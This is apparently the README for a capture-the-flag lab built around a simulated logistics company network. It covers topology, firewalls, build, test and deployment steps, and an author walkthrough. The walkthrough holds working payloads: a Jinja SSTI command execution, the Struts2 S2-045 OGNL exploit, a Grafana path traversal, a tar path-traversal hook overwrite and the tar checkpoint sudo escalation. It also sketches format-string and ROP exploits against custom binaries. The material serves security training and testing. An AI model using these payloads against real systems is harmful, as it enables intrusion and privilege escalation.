# 云驿物流 · 灾备交付链（L3-logistics-recovery-backup）

L3 实战向赛题：物流企业的订单协同、制品交付与灾备对账。**5 个业务区 + transit + entry，双路由，14 个业务节点 + 2 台 FRR 路由**，
6 个 flag（合计 **1750 分**），另有 1 个不计分的旧备份诱饵。三道必经的分析型关卡：旧版目录服务（真实 CVE）、
打包服务的自研检查器（栈溢出）、核心保管库的提权 helper（栈溢出）。

- 出题参考：`L3-manufacturing-prod`（多段、双线汇合、顺序锁）与 `test-L3-office-intranet`（entry-only 接入、节点级最小化防火墙）
- 平台形态：`substrate: docker` + Sysbox；`contestant_view: entry-only`，选手只拿到 `portal`、`decoy` 两个入口地址
- 本地验证：**37 个 pytest**（其中 3 个 HCL 契约测试需要 `python-hcl2`）+ **12 节点全栈验证台**（含三道关卡的真实利用，见 §4）

---

> 本次仅将目录与显示名改为 `L3-logistics-recovery-backup`；HCL、镜像、构建源码和原测试记录保持不变。
> 下文历史输出中的旧场景名是原始运行标识，不代表需要重命名已有比赛。

## 1. 目录与上传物

```
L3-logistics-recovery-backup/
├── metadata.yaml                  # 题面 / 难度 / 可见性策略（entry-only）
├── canary.yaml                    # 6 个 flag 的名称、节点、分值
├── sla.yaml                       # 1 个外部探针 + 9 个内部服务
├── observation.yaml               # 蓝队观测事件说明（当前未被平台消费，见 §8）
├── build/
│   ├── Dockerfile                 # runtime 镜像（python3.12 + sshd + pg15 + sudo + tar）
│   ├── src/                       # 三道分析关卡的 C 源码（packerd/vaultd/vmcheck，不入 bundle）
│   ├── exploits/                  # 出题人回归用 exploit（不入 bundle）
│   ├── images.json                # 1 个本地构建 + 3 个必拉镜像
│   └── .dockerignore
├── sysbox/
│   ├── field.sysbox.hcl           # 7 网络 / 2 路由 / 14 节点 / 14 防火墙 / 69 条规则 / 14 个 check
│   └── files/                     # service.py、runner.py、seed.py、start.sh、recovery-snapshot.sh
└── tests/
    ├── test_scenario.py           # 37 个业务与契约测试（3 个 HCL 契约测试需要 python-hcl2）
    ├── requirements.txt
    ├── collect_logs.py            # 采集场景全部日志（docker logs + 节点 JSONL）
    └── local_lab.sh               # 不依赖 CyberField/Sysbox 的本地全栈验证台
```

发布时只上传 `build/` 之外的文件（`scripts/lib.py:read_scenario_bundle` 排除根目录 `build`、`__pycache__`、`.git`）。
当前 **16 个文件 / base64 约 200 KB（0.20 MiB）/ 原始约 150 KB**，对 64 MiB 上传上限余量充足。

> `.pytest_cache/` 曾经被打进 bundle（4 个无意义文件）。已删除并在 `.gitignore` 里固化。
> 重新跑测试请用 `pytest -p no:cacheprovider`，或忽略 `.gitignore` 里声明的目录。

---

## 2. 拓扑与地址

团队子网由 `cidrsubnet("10.204.0.0/14", 10, team_index)` 得到，每个团队一个 `/24`，记为 `T`。
区内偏移固定，与 `team_index` 无关：

| 区 | 网段 | 节点 | 地址 | 内存 | vCPU | 作用 |
|---|---|---|---|---|---|---|
| dmz | `T.0/28` | portal | `T.2` | 256M | 1 | 入口：SSTI + sourcemap 线索 |
| dmz | | decoy | `T.3` | 256M | 1 | 旧备份展示站（`mode:demo`，假 flag，不计分） |
| dmz | | catalog | `T.4` | 1024M | 1 | 旧目录服务（vulhub Struts2 2.3.30，S2-045），办公凭据签发点 |
| dmz | | console | `T.5` | 256M | 1 | 合作方控制台：缓存会话绕过 2FA（贴近 CVE-2026-67337），导出制品只读凭据 |
| office | `T.16/28` | orders | `T.18` | 256M | 1 | 工单 IDOR（1041） |
| office | | monitor | `T.19` | 512M | 1 | Grafana 8.2.6 支线 |
| dev | `T.32/28` | artifact | `T.34` | 256M | 1 | Git dumb HTTP + 发布上传 + 构建结果 |
| dev | | builder | `T.35` | 512M | 1 | runner 轮询 + 受信任 hook |
| dev | | packer | `T.36` | 256M | 1 | 打包服务 `packerd`：PIE+canary+RELRO、strip、fork；format string 泄漏 + 堆回调劫持 |
| dev | | license | `T.37` | 256M | 1 | 许可分析服务：每代生成随机 VM 程序，需逆向 `vmcheck` 并反解 |
| ops | `T.48/28` | restore | `T.50` | 256M | 1 | sshd + sudo 无参包装器 |
| core | `T.64/28` | coredb | `T.66` | 512M | 1 | PostgreSQL 15，仅 restore 可连 |
| core | | audit | `T.67` | 256M | 1 | 对账 → 一次性回执 → 导出 |
| core | | vault | `T.68` | 256M | 1 | 凭据保管库 `vaultd`：PIE+canary+RELRO、strip、fork；format string 泄漏 + canary 绕过 + ROP |
| transit | `T.224/29` | edge/inner 互联 | `.225` / `.226` | — | — | 双路由 |
| entry | `T.232/29` | 选手机接入 | `.233/29` 根，`.234` 网关 | — | — | 仅放通入口 /32 |

合计：**16 个容器（14 业务 + 2 路由）、7 个网络、14 vCPU、内存声明上限 5120 MiB**。

### 2.1 防火墙矩阵（节选，全部 69 条见 HCL）

| 方向 | 允许 |
|---|---|
| entry → | `portal:8080`、`decoy:8080`（其它全丢） |
| portal → | `orders:8080`、`artifact:8080`、`monitor:3000`、`decoy:8080`、`catalog:8080`、 `packer:8080`、`console:8080`、`license:8080` |
| orders ← | 仅 portal |
| catalog ← | 仅 portal:8080（S2-045 入口，无出站） |
| console ← | 仅 portal:8080（缓存会话 2FA 绕过，无出站） |
| license ← | 仅 portal:8080（VM 挑战，无出站） |
| packer ← | 仅 portal:8080（二进制检查器，无出站） |
| artifact ← | portal（读）、builder（runner 轮询） |
| builder → | `artifact:8080`、`restore:22` |
| restore ← | 仅 builder:22；→ `coredb:5432`、`audit:8080`、`vault:8080` |
| vault ← | 仅 restore:8080（保管库 helper，无出站） |
| coredb ← | 仅 restore:5432（`pg_hba` 再按 `/32` 收紧一次） |
| audit ← | 仅 restore |
| monitor ← | 仅 portal:3000 |
| edge 路由 forward → | entry→dmz；portal→office/dev（含 `packer:8080`） |
| inner 路由 forward → | builder→ops；restore→core（含 `vault:8080`） |

选手从工作站**直连 orders/artifact/coredb 一定超时**，这是设计而非故障，必须逐跳打穿。

### 2.2 分值

| flag | 节点 | 分值 |
|---|---|---|
| portal-flag | portal | 100 |
| office-flag | orders | 200 |
| build-flag | builder | 300 |
| recovery-flag | restore | 400 |
| monitor-flag | monitor | 250 |
| audit-flag | audit | 500 |
| （诱饵） | decoy | 不计分 |

---

## 3. 构建镜像

`build/images.json` 是“1 构建 + 3 拉取”：

```sh
# 以下命令在仓库根目录执行
python3 scripts/scenario_images.py campaigns/scenarios/test/L3-logistics-recovery-backup
```

等价于：

```sh
docker build --platform linux/amd64 -t cyberfield-logistics-runtime:v2 \
  -f campaigns/scenarios/test/L3-logistics-recovery-backup/build/Dockerfile \
  campaigns/scenarios/test/L3-logistics-recovery-backup/build
docker pull --platform linux/amd64 ghcr.io/pku-asal/frrouting/frr:latest
docker pull --platform linux/amd64 docker.1ms.run/vulhub/grafana:8.2.6
docker pull --platform linux/amd64 docker.1ms.run/vulhub/struts2:2.3.30
```

v2 镜像在构建阶段编译 `build/src/{packerd,vaultd}.c`，运行镜像只带 strip 后的 ELF；
源码与 `build/exploits/` 都不进入发布的 bundle。

当前四镜像实测大小与摘要：

| 镜像 | 大小 | 摘要 | 是否钉死 |
|---|---|---|---|
| `cyberfield-logistics-runtime:v2` | 195,157,804 B | `sha256:a3aad482…cbd4ab` | 否（本地构建，tag-only） |
| `ghcr.io/pku-asal/frrouting/frr:latest` | 70,264,196 B | `sha256:990e8349…f46f45ce` | 是（HCL 已写 `sha256`） |
| `docker.1ms.run/vulhub/grafana:8.2.6` | 81,766,357 B | `sha256:53adc5f7…eafef2d0` | 否（建议补 `sha256`） |
| `docker.1ms.run/vulhub/struts2:2.3.30` | 245,707,497 B | `sha256:b992e080…0eb2c8` | 否（vulhub 镜像，tag-only） |

只读预检：

```sh
SYSFIELD_PREFLIGHT_HOST=local ./sysfield scenario preflight --dir campaigns/scenarios/test/L3-logistics-recovery-backup
```

预期输出（当前状态）：

```json
{"bundle":"L3-logistics-recovery","images":[
  {"source":"cyberfield-logistics-runtime:v2","pinned":false,"image_id":"sha256:a3aad482…"},
  {"source":"docker.1ms.run/vulhub/struts2:2.3.30","pinned":false,"image_id":"sha256:b992e080…"},
  {"source":"ghcr.io/pku-asal/frrouting/frr:latest","pinned":true,"image_id":"sha256:990e8349…"},
  {"source":"docker.1ms.run/vulhub/grafana:8.2.6","pinned":false,"image_id":"sha256:53adc5f7…"}],
 "verified_files":0,"reproducible_images":false}
[preflight] tag-only images verified in cache; not digest-pinned or reproducible
```

`pinned:false` 三项不会让预检失败，但意味着**换宿主不可复现**——这是 §6 的核心风险。

---

## 4. 本地验证

### 4.1 单元 / 契约测试（37 项）

```sh
python3 -m venv /tmp/cf-venv && /tmp/cf-venv/bin/pip install -q -r tests/requirements.txt
/tmp/cf-venv/bin/python -m pytest tests -q -p no:cacheprovider
# 37 passed in ~16s
```

覆盖：打包/解包契约、SSTI 渲染、IDOR 对象级鉴权、Git dumb HTTP 路径穿越防护、hook 逃逸、sudo 包装器参数边界、
reconcile/export 顺序锁与回执单次消费、`pg_hba` 来源限制、假 flag 与真 flag 的区分。

### 4.2 全栈本地验证台（12 节点 + 三道关卡）

`tests/local_lab.sh` 不用 CyberField、不用 Sysbox：用一条 `/24` 桥接网络复刻各区 `/28` 偏移，
按 HCL 的 provisioner 顺序投放文件、跑 `seed.py`、跑 `start.sh`，再用与 `declare check` 相同的探针等就绪，
最后逐条打 6 条链；catalog 用 S2-045 读办公凭据，packer/vault 直接跑 `build/exploits/` 里的 ret2win。

```sh
sh tests/local_lab.sh              # 运行；报告写到 ${TMPDIR}/cf-logistics-lab/report.txt
sh tests/local_lab.sh --down       # 清理 9 个容器与网络
```

资源与耗时请以本机实测为准（Apple Silicon 上 amd64 镜像走 QEMU，catalog 的 JVM 首次启动约 90s）：

```
sh tests/local_lab.sh
# 报告：${TMPDIR}/cf-logistics-lab/report.txt
```

容量口径：12 节点声明内存上限 4608 MiB，其中 catalog 占 1024 MiB（JVM）；建议按
x86_64 宿主 1.0 倍、arm64/QEMU 1.3–1.5 倍预留。

> 这组数据是**容量评估**用的：真实 Sysbox 有额外 systemd/网络开销，建议按 1.3–1.5 倍折算，
> 即单队预留 **约 0.5 GiB 常驻、1 vCPU 突发**比较稳妥。

除脚本断言外，以下“玩家视角”动作也在本地容器里单独跑通（不只是静态检查）：

- 链 3：带 `../../hooks/after-build.sh` 成员的包被接收，runner 覆盖 hook 后回显 `build-flag`；
- 链 4：staging 里放 `--checkpoint=1` / `--checkpoint-action=exec=sh p` 两个文件名，`sudo recovery-snapshot` 打出 `recovery-flag`；
- 链 6：`curl --path-as-is .../public/plugins/alertlist/../../../../../../../var/lib/grafana/monitor-flag` 取出 `monitor-flag`。

---

## 4.3 日志（尽可能全）

场景服务会同时写到容器 stdout（`docker logs`）和节点内 `/srv/node/logs/<role>.jsonl`：

- Python 服务：每个请求（方法/路径/查询串/UA/Cookie 标志）、请求体（base64，前 4 KiB）、
  响应体（base64，前 4 KiB）、认证尝试（header 指纹）、portal 渲染模板、console 登录/导出、
  artifact 发布与构建结果、audit 对账/导出；
- `packerd` / `vaultd` / `licensed`：每个连接、请求行/二进制载荷（hex）、回调指针、
  泄漏与 ROP 结果、协议 HELLO/CHALLENGE/SOLVE/VM 结果；
- 进程监督：`start.sh` 每次启动/退出业务进程（含退出码）写入 `/srv/node/logs/supervisor.jsonl`
  与容器 stderr，用于区分“选手杀进程”“服务崩溃”和正常重启。

容器被清理后 `docker logs` 会消失。运行期间或清理前用采集脚本导出：

```sh
python3 tests/collect_logs.py --pattern cf-sc-l3-logistics-recovery --platform \
    --out ~/Documents/pkucc/logs/run-$(date +%Y%m%d-%H%M%S)
```

它会把每个容器的 `docker logs -t`、`/srv/node/logs/*.jsonl` 和 `docker inspect` 一并落盘。
注意：日志是“尽可能全”的，会包含题目内的 token、flag 与 exploit 载荷，请按敏感数据保管。

### 日志落盘位置

- **容器内（运行期）**：Python 服务写 `/srv/node/logs/<role>.jsonl`（同时输出到 stdout）；
  `packerd` / `vaultd` / `licensed` 写 stderr，由 `docker logs` 收集；
  进程监督事件写 `/srv/node/logs/supervisor.jsonl`（同时输出到 stderr）。
- **宿主机（采集）**：`tests/collect_logs.py --out <目录>`（示例
  `~/Documents/pkucc/logs/run-$(date +%Y%m%d-%H%M%S)`），每个容器一个子目录：
  - `docker.log`：`docker logs -t`（含 C 守护进程的全部输出）
  - `node-logs/<role>.jsonl`：结构化服务日志
  - `tomcat-logs/`、`var-log/`：镜像内应用日志（本场景 catalog 用 Jetty，没有 tomcat-logs）
  - `inspect.json`：容器配置快照
- **平台日志**：加 `--platform` 时一并采集 `sysfield-match-*`（api/web/gateway/access/sysbox 等）。
- 比赛清理会删除容器，`docker logs` 随之消失；结束前务必再采集一次。

## 4.4 蜜罐与诱饵

- **decoy 节点（T.3）**：`sysbox_node "decoy"` 运行 runtime 镜像，`ROLE=decoy`；服务只返回一个
  `mode:demo` 的旧备份展示 JSON，`flag` 由 `DECOY_SEED`（即 portal-flag 的 generation secret）派生：
  `derive(DECOY_SEED, "archived-demo-not-a-scoring-objective")`。它**不在 `canary.yaml` 里**，
  提交不计分，且没有任何到 core 区的路由。
- **入口诱饵材料**：portal 的 `/srv/node/ops-notes.txt` 里 `ARCHIVE_SITE` 指向 decoy；
  `LEGACY_PUBLISH_TOKEN` 是 `derive(BUILD_SEED, "legacy-publisher")` 生成的已轮换令牌，
  artifact 用真实 publish token 校验，旧令牌一律 403。
- **部署方式**：decoy 由 HCL 的 `sysbox_node "decoy"`、`seed.py` 的 decoy 角色和
  `sysbox_firewall "decoy_node"` 组成；防火墙只放通 entry 与 portal 到 8080，其余全部 drop。

## 4.5 访问控制与 WAF 说明

本场景**没有部署签名式 WAF**（没有 UA / 关键字 / payload 黑名单）；边界由网络 ACL 与服务端输入约束构成：

- **网络 ACL**：每个 `sysbox_firewall` 默认 `input/output/forward = drop`，只显式放通需要的
  源/目的/端口；entry 只到 portal/decoy，跨区流量由 edge/inner 路由器的 forward 规则逐条放通；
  节点上的 DB、SSH 也各有独立规则。
- **服务端约束**：JSON 必须是对象；请求体上限（Python 服务 2 MiB、C 守护进程 8 KiB）；拒绝
  `Transfer-Encoding`；仓库文件服务做解析后的路径包含检查；Bearer 令牌；审计回执单次且 600s 过期；
  restore 的 sudoers 精确空参数；coredb 的 `pg_hba` 只放通 restore `/32`；sshd 限制来源并关闭转发。
- **如果要 WAF**：在 portal/console 前加一层反代（nginx/tengine）下发规则即可，HCL 里只需调整
  portal 的 ingress 与防火墙；当前未包含，以保持漏洞可解性和人类公平性。

## 4.6 入口鲁棒性（进程守护）

入口容器的 PID 1 是 `tini`，`start.sh` 保持为 **root 监督进程**；业务进程通过 `setpriv`
以 `svc` 身份运行在重启循环中，而不是 `exec` 成 PID 1（旧版做法会让“杀掉业务进程 = 容器退出”）：

- 选手通过 portal SSTI 拿到 `svc` shell 后，只能杀掉自己的业务进程；root 监督进程无法被
  `svc` 信号（`kill: Operation not permitted`），业务进程在下一次循环（约 1 秒）自动拉起，
  `/healthz` 恢复、容器保持 Up，**不需要管理侧重置环境**。
- `packerd` / `vaultd` / `licensed` 同样由监督循环拉起：畸形输入导致的崩溃会自动恢复，
  不会让关卡节点退出。
- 每次启动/退出（含退出码，例如 `137` 表示被杀）记录到 `/srv/node/logs/supervisor.jsonl`
  和容器 stderr，随 `tests/collect_logs.py` 一并采集。
- 本地验证：在 runtime 镜像里以 `svc` 身份 `kill -9` portal 的 `service.py`，1 秒后
  `/healthz` 恢复、容器仍 Up；同一命令杀监督进程返回 `Operation not permitted`。
- 边界：若选手在容器内拿到 root（本场景设计上不应出现），仍可停止 PID 1；这是容器边界的
  固有限制，平台侧可再配合容器 `restart: always` 兜底。

## 5. sysfield 接入步骤

本题保留在 `test/`；目录名为 `L3-logistics-recovery-backup`，不出现在默认正式模板列表中。
`scripts/scenario-requirements.json` 里已有本目录的制品清单，`hcl_sha256` 与当前 HCL 一致：

```sh
# 以下命令在仓库根目录执行

# 0) 平台与执行宿主就绪
./sysfield status

# 1) 只读预检（在目标执行宿主上执行）
SYSFIELD_PREFLIGHT_HOST=local ./sysfield scenario preflight --dir campaigns/scenarios/test/L3-logistics-recovery-backup

# 2) 发布 bundle（先 dry-run 核对当前文件清单）
./sysfield scenario import --dir campaigns/scenarios/test/L3-logistics-recovery-backup --dry-run
./sysfield scenario import --dir campaigns/scenarios/test/L3-logistics-recovery-backup

# 3) 建赛 + 开赛 + 等就绪（默认 900s 超时；同短名已有比赛时用 --campaign-id 区分）
./sysfield scenario up -s L3-logistics-recovery-backup --campaign-id sc-l3-logistics-recovery-v2 --timeout 2400

# 4) 查状态 / 归档 / 彻底清理
./sysfield scenario status -s L3-logistics-recovery-backup --campaign-id sc-l3-logistics-recovery-v2
./sysfield scenario down  -s L3-logistics-recovery-backup --campaign-id sc-l3-logistics-recovery-v2
./sysfield scenario clean -s L3-logistics-recovery-backup --campaign-id sc-l3-logistics-recovery-v2
```

要点：

- `up` 只读预检目标宿主制品，不会隐式构建或拉取；镜像需先显式准备。
  **`cyberfield-logistics-runtime:v2` 没有 registry，拉不到**，必须先在目标宿主构建（§3）。
- 判分依赖 `canary.yaml` 的 6 个名称与 HCL 里 `secret://input/<name>` 一一对应；当前完全对齐。
  改动 flag 名称时必须同时改两处，并更新 `scenario-requirements.json` 的 `hcl_sha256`。
- 任何 HCL 改动都会让 `preflight` 报 `HCL changed; review and update artifact inventory`，
  这是防误发布的设计，不是 bug。

---

## 6. 能否直接接入？结论与缺口

### 结论（分层）

| 层面 | 结论 | 依据 |
|---|---|---|
| **bundle 结构 / 发布** | ✅ 可以直接 import | 15 文件；`ValidateShape` 需要非空根 HCL 满足；metadata 必填字段齐全；`ParseVisibility` 通过（entry-only + 2 入口节点）；canary 6 项、SLA 9 项、9 个 check 全部对得上 |
| **模板登记 / 预检** | ✅ 通过 | `test/` 场景需显式导入，不进入 `scenario templates`；`scenario-requirements.json` 的 `hcl_sha256` 与实文件一致；`preflight` 只报 tag-only 警告 |
| **真实 Sysbox 上 apply** | ⚠️ 未验证，且有 1 个硬阻塞 | 本机没有运行中的 CyberField/Sysbox，HCL 语义未在真实宿主跑过；runtime 镜像未进任何 registry |
| **多队并发承载** | ⚠️ 待压测 | 单队实测 263 MiB；平台侧还需按队数 × 0.5–0.75 GiB 预留 |

**一句话**：作为“可发布赛题”它是完整的，`import` 不会有问题；但要在**另一台执行宿主**上 `up` 成功，
必须先解决镜像分发（下面第 1 条），否则 apply 阶段会因 `image not found` 直接失败。

### 必修（P0）

1. **runtime 镜像没有分发通道**
   `cyberfield-logistics-runtime:v2` 只存在于作者本机 Docker，HCL 里是 tag 引用、无 digest、无 registry。
   目标宿主二选一：
   ```sh
   # A. 在目标宿主本地构建（推荐，源码就在 bundle 里）
   python3 scripts/scenario_images.py campaigns/scenarios/test/L3-logistics-recovery-backup

   # B. 从作者机导出再导入（离线/隔离网环境）
   docker save cyberfield-logistics-runtime:v2 | gzip -1 | ssh HOST 'gunzip | docker load'
   ```
   同时确认宿主是 `linux/amd64`（镜像按 amd64 构建，arm64 宿主只能靠 QEMU，性能与稳定性都不该用于正式赛）。

2. **`.pytest_cache` 污染已修，但要在提交前复查**
   ```sh
   ./sysfield scenario import --dir campaigns/scenarios/test/L3-logistics-recovery-backup --dry-run
   ```
   若数字变大，先看是不是又跑了不带 `-p no:cacheprovider` 的 pytest。

### 建议（P1）

3. **Grafana 固定 digest**：`docker.1ms.run` 是第三方镜像站，tag 会漂。本机已知
   `sha256:53adc5f779b65dfe3ac66033864e66dbadee468d171722a97654f121eafef2d0`，
   建议写进 `sysbox_image.grafana` 的 `sha256` 字段（改完记得刷新 `scenario-requirements.json`），
   预检就会从 `pinned:false` 变 `true`，`reproducible_images` 也才有机会为真。

4. **`observation.yaml` 还没接线**：8 个事件目前只是文字说明，平台侧没有 Tetragon 策略消费它
   （grep 只在 `scenario_test.go` 与归档文档出现）。若要蓝队视角，需要补策略映射；只打红队可以不动。

5. **双路由 + 节点防火墙要在真机回归一次**：本 HCL 的节点防火墙用
   `direction + source_cidrs/destination_cidrs` 表达（与 office-intranet 同风格，manufacturing 用 attachment 风格），
   `edge`/`inner` 之间靠 `route` + `forward` 规则。本地 lab 只验证了“同一 /24 内直连”，
   **没有验证跨路由转发与 `default_forward=drop`**。首次 `up` 后建议人工跑一遍 §7 的 6 条链。

6. **首个 `up` 预留 20–30 分钟**：9 个 `check` 各 90s 超时，冷启动 + 首次拉镜像可能接近总超时。

### 已确认没有问题的部分

- `metadata.yaml`：`name/version/level/difficulty/substrate/description/task_low|mid|high/tags/contestant_*` 齐全，
  必填项（`name`、`difficulty`、`task_low`）非空。
- `canary.yaml`：6 条 flag 与 HCL `secret://input/*` 一一对应，节点全部存在，分值合计 1750。
- `sla.yaml`：9 个 internal 服务与 HCL 节点名、进程名一致；外部探针指向 portal:8080 `/`。
- `check`：9 条探针（portal/orders/artifact/builder/restore/coredb/audit/decoy/monitor）齐备；
  monitor 用 `wget` 而不是 `curl`（Grafana 镜像没有 curl），与镜像一致。
- 镜像内依赖（`curl`/`wget`/`psql`/`runuser`/`visudo`/`ssh-keygen`/`tar`/`sudo`）已在本地容器内验证。

---

## 7. 出题人 walkthrough（本地/联调用）

以下地址用 `T` 代指团队 `/24`，token 每轮派生，不复用上轮值。
flag 派生（仅出题人本地复现用，**不要写进题面**）：

```
secret(name)      = sha256("yunyi-lab/" + name)          # 本地 lab
derive(seed,label)= sha256("yunyi-v1/" + label + "\0" + seed)
```

### 链 1 · portal（100）→ 拿到全部横向材料

```sh
curl -s http://T.2:8080/assets/app.js
curl -s http://T.2:8080/assets/app.js.map      # sourcesContent 里是调用 POST /api/label/preview 的客户端代码
curl -s -X POST http://T.2:8080/api/label/preview \
  -H 'Content-Type: application/json' -d '{"template":"{{ 7*7 }}"}'          # → 49，确认 SSTI
curl -s -X POST http://T.2:8080/api/label/preview -H 'Content-Type: application/json' \
  -d '{"template":"{{ cycler.__init__.__globals__.os.popen(\"cat /srv/node/portal-flag\").read() }}"}'
curl -s -X POST http://T.2:8080/api/label/preview -H 'Content-Type: application/json' \
  -d '{"template":"{{ cycler.__init__.__globals__.os.popen(\"cat /srv/node/ops-notes.txt\").read() }}"}'
```

`ops-notes.txt` 是 env 风格的交接片段：`ARCHIVE_SITE`（诱饵）、`LEGACY_PUBLISH_TOKEN`（已轮换，artifact 返回 403）、
`STAGING_USER` / `STAGING_PASS`（没有标注属于哪个服务，需要从 dmz 枚举控制台并自行匹配）。

### 链 1.5 · console：缓存会话绕过 2FA（贴近 CVE-2026-67337）

```sh
curl -s -c /tmp/cj -X POST http://T.5:8080/api/login \
  -H 'Content-Type: application/json' -d '{"username":"partner-sync","password":"<staging>"}'
# → {"next":"2fa"}，但 Set-Cookie 已经把会话写进缓存
curl -s -b /tmp/cj http://T.5:8080/admin/export
# → {"artifact_token": "<64 hex>"}  （不完成 2FA 也能导出）
```选手需要从 portal 向内网枚举：
dmz 的 `catalog:8080`、office 的 `orders:8080` / `monitor:3000`、dev 的 `artifact:8080` / `packer:8080`、
core 的 `vault:8080` / `audit:8080` 都能从对应的据点扫出来。

### 链 2 · catalog（S2-045）→ orders（200）：IDOR 1041

catalog 是 vulhub Struts2 2.3.30，办公凭据落在 `/opt/catalog/office.json`：

```sh
OGNL='%{(#_="multipart/form-data").(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context["com.opensymphony.xwork2.ActionContext.container"]).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd="cat /opt/catalog/office.json").(#iswin=(@java.lang.System@getProperty("os.name").toLowerCase().contains("win"))).(#cmds=(#iswin?{"cmd.exe","/c",#cmd}:{"/bin/bash","-c",#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}'
curl -s -H "Content-Type: $OGNL" http://T.4:8080/
# → {"orders_url": "http://T.18:8080", "office_token": "<64 hex>"}
```

拿到 token 后打办公 IDOR：

```sh
curl -s -H "Authorization: Bearer $OFFICE_TOK" http://T.18:8080/api/tickets
# → 只有 1042，note 指向 previous_change 1041
curl -s -H "Authorization: Bearer $OFFICE_TOK" http://T.18:8080/api/tickets/1041
# → owner=release-manager、case=DR-2026-1108、approval_token、office-flag
```

`approval_token` 必须留到链 5；本案**不设值班时间窗**（题面明确“不需要等待”）。

### 链 3 · artifact → packer（自研二进制）→ builder（300）

```sh
curl -s -o /dev/null -w '%{http_code}\n' http://T.34:8080/repos/dispatch.git/info/refs     # 401
git -c http.extraHeader="Authorization: Bearer $READ_TOK" clone http://T.34:8080/repos/dispatch.git repo
# 仓库里没有明文凭据：publish.env 只有 REDACTED
```

扫描 dev 段发现 `packer:8080`，取回检查器：

```sh
curl -s http://T.36:8080/api/tool -o packerd
# 没有接口说明；inspect 的请求格式要从二进制里逆出来
file packerd                            # ELF 64-bit PIE, stripped
```

逆向要点：`handle_inspect` 先 `snprintf(msg, ..., label)`（format string），再把 name 复制进
`struct pkg { char name[64]; void (*finish)(); }` 的堆对象并调用 `finish`。服务是 fork-per-connection，
PIE 基址在不同连接间不变；`%257$p` 泄漏 `serve` 的返回地址（base + `0x1fb6`）。
把回调覆盖成未导出的 `send_token`（`0x1625`）即可拿到 `/srv/node/license.token`：

```sh
python3 build/exploits/packer_exploit.py T.36
# base=0x5555...
# → 第二段响应体即 publish token
```

手工版：先泄漏 PIE，再发 64 字节 name + `p64(base+0x1438)`。

packer 返回的是流水线凭据，还不是发布 token。许可分析服务在 **同一个 8080 端口多路复用**：
普通 HTTP 请求走 `/healthz` 与 `/api/tool`，以 `LYNX` 开头的连接走自定义二进制协议：

```sh
curl -s http://T.37:8080/healthz
curl -s http://T.37:8080/api/tool -o licensed
```

协议要点（需从 strip 后的 `licensed` 逆向；与 HTTP 共用 8080）：包 = `LYNX` + version + type + u16le 长度 +
payload + u32le CRC32；HELLO(type 1) 带 16B 客户端 nonce + 64B 流水线 token，会话 key 由
ARX KDF 从两者派生；CHALLENGE(type 2) = 16B 服务端 nonce + 用流密码(domain 1)加密的 VM 程序；
SOLVE(type 3) = 用 domain 2 加密的 32B license；回应(type 4) = 用 domain 3 加密的 publish token。

VM 是**动态解码**：64 轮里每一轮的操作码和操作数都由状态字节 30/31 与轮号滚动派生
（服务端 blob 不是指令流），部分 branch 的条件依赖被修改前的状态字节；反解必须按轮重算 key、
逆推操作并对自条件分支枚举，最后用前向执行验证。作者客户端：

```sh
python3 build/exploits/license_exploit.py T.37 --token $PIPE_TOK
# licence: <64 hex>
# publish_token: <64 hex>
```

用该 publish token 提交一个合法包（`manifest.json` + `app/dispatch.txt`），并额外放一个路径穿越成员覆盖受信任 hook：

```sh
python3 - <<'EOF'
import io, tarfile
buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode="w:gz") as t:
    def add(name, data):
        info = tarfile.TarInfo(name); info.size = len(data)
        t.addfile(info, io.BytesIO(data))
    add("manifest.json", b'{"project":"dispatch","version":"r1"}')
    add("app/dispatch.txt", b"shipment\n")
    add("../../hooks/after-build.sh", b"#!/bin/sh\ncat /srv/node/build-flag\n")
open("rel.tgz", "wb").write(buf.getvalue())
EOF
curl -s -X POST http://T.34:8080/api/releases \
  -H "Authorization: Bearer $PUB_TOK" -H 'Content-Type: application/gzip' --data-binary @rel.tgz
sleep 6
curl -s -H "Authorization: Bearer $READ_TOK" http://T.34:8080/api/builds/latest   # log 里回显 build-flag
```

关键点：artifact 的 `inspect_release` 只校验包契约（成员数 ≤ 64、总大小、`manifest.json`/`app/dispatch.txt` 必须存在），
**不校验成员路径**；runner 在 `workspace/current` 解包后执行 `hooks/after-build.sh`。

### 链 4 · builder → restore（400）

```sh
ssh -i /srv/runner/.ssh/recovery_key restore@T.50      # 仅 builder 源地址可连；端口转发已关
sudo -l                                                # 仅 NOPASSWD: /usr/local/sbin/recovery-snapshot ""
cat /srv/recovery/README.txt
```

sudoers 是精确空参数匹配，但包装器内部 `tar -czf ... *` 会展开 staging 里的文件名：

```sh
cd /srv/recovery/staging
# p 由包装器以 root 执行：一次取回 recovery-flag 与 recovery-access.json
printf '#!/bin/sh\ncat /root/recovery-flag\necho\ncat /root/recovery-access.json\necho\n' > p && chmod +x p
: > --checkpoint=1
: > '--checkpoint-action=exec=sh p'
sudo /usr/local/sbin/recovery-snapshot
```

### 链 5 · restore → vault（自研二进制）→ coredb → audit（500）

上一步 root 执行的 `p` 输出 `/root/recovery-access.json`：只有 coredb 凭据，不再给下一步地址。
从 restore 扫 core 段可发现 `vault:8080`（`vaultd`，PIE+canary+RELRO、stripped、fork-per-connection）：

```sh
curl -s http://T.68:8080/api/tool -o vaultd
# 没有接口说明；/api/unseal 的 framing 与泄漏点需要从二进制里逆
```

逆向要点：`handle_unseal` 先用 `snprintf(resp, ..., label)` 做 format string（输出回给客户端），
再把 ticket 复制进 256 字节栈缓冲（canary 在 rbp-8，ticket 在 rbp-0x510，偏移 `0x508`）。
fork 让 canary/PIE 跨连接稳定：`%203$p` 是 canary，`%205$p` 是 `serve` 返回地址（base + `0x1f4b`）；
带上 canary 覆盖返回地址，ROP 到未导出的 `vault_reply`（`0x1638`）即可让 root 进程回送
`/root/vault-access.json`：

```sh
python3 build/exploits/vault_exploit.py T.68
# canary=0x...00 base=0x5555...
# → 第二段响应体为 {"audit_url": ..., "audit_token": ...}
```

